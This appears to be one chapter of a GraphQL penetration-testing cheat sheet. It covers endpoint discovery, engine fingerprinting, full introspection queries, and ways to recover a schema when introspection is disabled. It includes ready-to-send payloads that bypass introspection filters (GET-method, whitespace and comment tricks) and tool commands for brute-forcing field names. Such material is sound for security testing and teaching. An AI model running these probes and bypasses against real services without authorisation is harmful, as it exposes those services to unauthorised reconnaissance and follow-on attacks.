# Discovery, Introspection & Schema Recovery

The whole game starts with the schema. This file: find the endpoint, fingerprint the
engine, run full introspection, and recover the schema when introspection is disabled.
Legend: `‹…›` placeholder · `▸` technique · `⚑` gotcha · `★` high-signal.

---

## §A — Find & fingerprint the endpoint

**▸ Universal probe ★.** Every GraphQL service resolves the reserved `__typename` on the
root. Send it to each candidate path:
```http
POST /graphql HTTP/1.1
Content-Type: application/json

{"query":"{__typename}"}
```
A GraphQL endpoint answers `{"data":{"__typename":"Query"}}` (or `"query"`). ⚑ A
"query not present"/400 can still be GraphQL with a bad request — look for GraphQL-shaped
JSON (`data`/`errors` keys), not just status.

**▸ Path sweep.** `/graphql /graphql/ /api /api/graphql /graphql/api /v1/graphql
/v2/graphql /query /gql /graphql/console /graphiql /playground /altair` (full list in
`01`). Automate with `ffuf`/`gobuster` + the `{__typename}` body, or use **graphql-cop**'s
discovery. ⚑ 404 on a path → retry with a `/v1`/`/v2` suffix.

**▸ Method / content-type probe.** Resend the universal query as **GET**
(`?query={__typename}`) and as **form-urlencoded** POST. A server that answers either is
CSRF-able and often introspection-bypassable (`§B`, `06`).

**▸ IDE/console discovery.** Hit `graphiql`, `playground`, `/console` (Hasura),
`/graphql` in a browser (Apollo Sandbox/Banana Cake Pop). An exposed, unauthenticated IDE
hands you the full schema and a runner.

**▸ Engine fingerprint with graphw00f ★.** It sends benign + malformed queries and matches
error wording to an engine (Apollo, graphene, graphql-ruby, Hasura, graphql-java, Yoga,
HotChocolate, …):
```bash
graphw00f -d -f -t https://‹host›/graphql     # -d detect endpoint, -f fingerprint
```
Why it matters: the engine decides default introspection state, whether suggestions leak,
batching support, filter-operator surface (Hasura), and the relevant CVEs (`01`).

**▸ Manual error fingerprint.** Trigger a field error and read the wording:
`"Did you mean"` → Apollo; `"Cannot query field"` → graphene; `"doesn't exist on type"` →
graphql-ruby; `"Validation error of type FieldUndefined"` → graphql-java.

---

## §B — Introspection (schema disclosure)

**▸ Probe introspection is on:**
```json
{"query":"{__schema{queryType{name}}}"}
```
Non-null `__schema` → introspection enabled → pull the whole schema.

**▸ Full introspection query ★.** Retrieves every type, field, argument, input, enum,
directive, and the root query/mutation/subscription names:
```graphql
query IntrospectionQuery {
  __schema {
    queryType { name }
    mutationType { name }
    subscriptionType { name }
    types { ...FullType }
    directives { name description args { ...InputValue } locations }
  }
}
fragment FullType on __Type {
  kind name description
  fields(includeDeprecated: true) {
    name description args { ...InputValue }
    type { ...TypeRef } isDeprecated deprecationReason
  }
  inputFields { ...InputValue }
  interfaces { ...TypeRef }
  enumValues(includeDeprecated: true) { name description isDeprecated deprecationReason }
  possibleTypes { ...TypeRef }
}
fragment InputValue on __InputValue { name description type { ...TypeRef } defaultValue }
fragment TypeRef on __Type {
  kind name
  ofType { kind name ofType { kind name ofType { kind name ofType { kind name } } } }
}
```
⚑ If it errors, delete the legacy directive flags `onOperation`/`onFragment`/`onField`
(older servers choke on them). ⚑ `includeDeprecated: true` surfaces **deprecated fields**
— frequently the ones devs forgot to lock down.

**▸ Visualize it.** Feed the JSON to **GraphQL Voyager** (interactive type graph) or
**InQL** to turn 5000 lines into a map; read it for by-id queries, mutations, and
sensitive fields.

---

## §C — Introspection disabled: recover the schema anyway

Introspection off is *obscurity*, not access control. Recover the schema with:

**▸ Field-suggestion harvesting ★.** Apollo/graphene return "Did you mean '‹x›'?" for a
near-miss field name — a direct leak of real field names:
```json
{"query":"{ productInfo }"}        → "Did you mean 'productInformation'?"
```
Walk type-by-type with near-miss guesses; each error names valid neighbours. ⚑ Suggestions
survive disabled introspection unless explicitly turned off (Apollo v4+
`hideSchemaDetailsFromClientErrors`).

**▸ Clairvoyance (automated suggestion-based recovery) ★.** Brute-forces field names with
a wordlist, parses suggestions, and rebuilds a Voyager/InQL-compatible schema JSON:
```bash
clairvoyance -o schema.json -w wordlist.txt https://‹host›/graphql
```

**▸ GET-method introspection bypass ★.** Introspection often blocked only for POST. Send
it as GET:
```http
GET /graphql?query=query%7B__schema%0A%7BqueryType%7Bname%7D%7D%7D HTTP/1.1
```

**▸ Regex-whitespace bypass ★.** A naive filter blocks the literal `__schema{`. GraphQL
ignores whitespace/commas between the token and the brace — insert a newline/space/comma:
```json
{"query":"query{__schema\n{queryType{name}}}"}
{"query":"query {__schema ,{queryType{name}}}"}
```

**▸ Content-type / method switch.** Retry introspection over form-urlencoded POST, with
`operationName`, or with an extra leading comment (`#x\n{__schema...}`) — any of these can
dodge a filter keyed on an exact byte pattern.

**▸ `__type` targeted enumeration.** Once you know (or guess) a type name, pull its fields
directly — useful when `__schema` is blocked but `__type` isn't:
```json
{"query":"{__type(name:\"User\"){name fields{name type{name kind ofType{name}}}}}"}
```

**▸ Deep recursive `__type` walk.** Chase field types outward to rebuild the graph:
```graphql
{ __type(name:"Query"){ fields{ name args{name type{name ofType{name}}} type{name ofType{name kind}} } } }
```

**▸ Error-leak differential.** Send malformed/partial selections and diff responses:
"field must have selection"/"cannot query field X on type Y" errors reveal types and
whether a field is scalar vs object — enough to reconstruct structure without suggestions.

---

## §D — Schema reconstruction workflow

```
endpoint ({__typename}) → engine (graphw00f) → introspection?
  yes → full IntrospectionQuery → Voyager/InQL map
  no  → suggestions + clairvoyance (schema.json) → Voyager/InQL map
        + GET/regex/content-type bypasses (often re-enable full introspection)
→ inventory: by-id queries (BOLA), mutations (BFLA), url/filter args (SSRF/injection),
  deprecated & "internal/admin" fields → hand off to 03/04/05/06
```

⚑ Even a partial schema is enough to start: one by-id query or one privileged-looking
mutation name justifies the next step. Keep the recovered schema JSON — InQL/Voyager and
your query templates (`08`) consume it directly.

Sources: [PortSwigger — GraphQL API vulnerabilities](https://portswigger.net/web-security/graphql),
[OWASP GraphQL Cheat Sheet](https://cheatsheetseries.owasp.org/cheatsheets/GraphQL_Cheat_Sheet.html),
[graphw00f](https://github.com/dolevf/graphw00f),
[clairvoyance](https://github.com/nikitastupin/clairvoyance),
[InQL](https://github.com/doyensec/inql).
